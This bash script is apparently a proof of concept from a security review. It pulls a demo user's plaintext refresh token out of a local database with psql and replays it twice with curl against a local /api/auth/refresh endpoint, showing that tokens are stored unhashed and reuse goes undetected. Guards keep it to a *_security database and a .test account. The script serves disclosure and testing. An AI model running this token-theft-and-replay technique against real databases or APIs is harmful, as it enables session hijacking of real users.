#!/usr/bin/env bash
# Demonstrates that RefreshToken.token is stored in plain text and is the
# ONLY thing POST /api/auth/refresh checks (see
# backend/src/controllers/auth.controller.ts), no device binding, no
# reuse detection. Reads victim's current token straight out of the
# database and replays it against the running local API.
set -euo pipefail

API_URL="${API_URL:-http://localhost:3000}"
DEMO_EMAIL="victim@demo.purrlabel.test"

if [ -z "${DATABASE_URL:-}" ]; then
  echo "DATABASE_URL is not set. Export it from backend/.env first." >&2
  exit 1
fi

case "$DATABASE_URL" in
  *_security*) ;;
  *)
    echo "Refusing to run: DATABASE_URL does not look like a *_security database." >&2
    exit 1
    ;;
esac

TOKEN=$(psql "$DATABASE_URL" -t -A -c "
  SELECT rt.token FROM \"RefreshToken\" rt
  JOIN \"User\" u ON u.id = rt.user_id
  WHERE u.email = '$DEMO_EMAIL' AND rt.expires_at > now()
  ORDER BY rt.created_at DESC
  LIMIT 1;
")

if [ -z "$TOKEN" ]; then
  echo "No valid refresh token found for $DEMO_EMAIL. Run 'npm run seed:demo' in backend/ first." >&2
  exit 1
fi

echo "Read $DEMO_EMAIL's refresh token directly from the database (plain text):"
echo "  $TOKEN"
echo
echo "Replaying it against $API_URL/api/auth/refresh, with no password and no prior app request:"
curl -sS -X POST "$API_URL/api/auth/refresh" \
  -H "Content-Type: application/json" \
  -d "{\"refreshToken\": \"$TOKEN\"}"
echo
echo
echo "Replaying the SAME token a second time (simulating the attacker using it again, or the legitimate user's next refresh colliding with it):"
curl -sS -X POST "$API_URL/api/auth/refresh" \
  -H "Content-Type: application/json" \
  -d "{\"refreshToken\": \"$TOKEN\"}"
echo
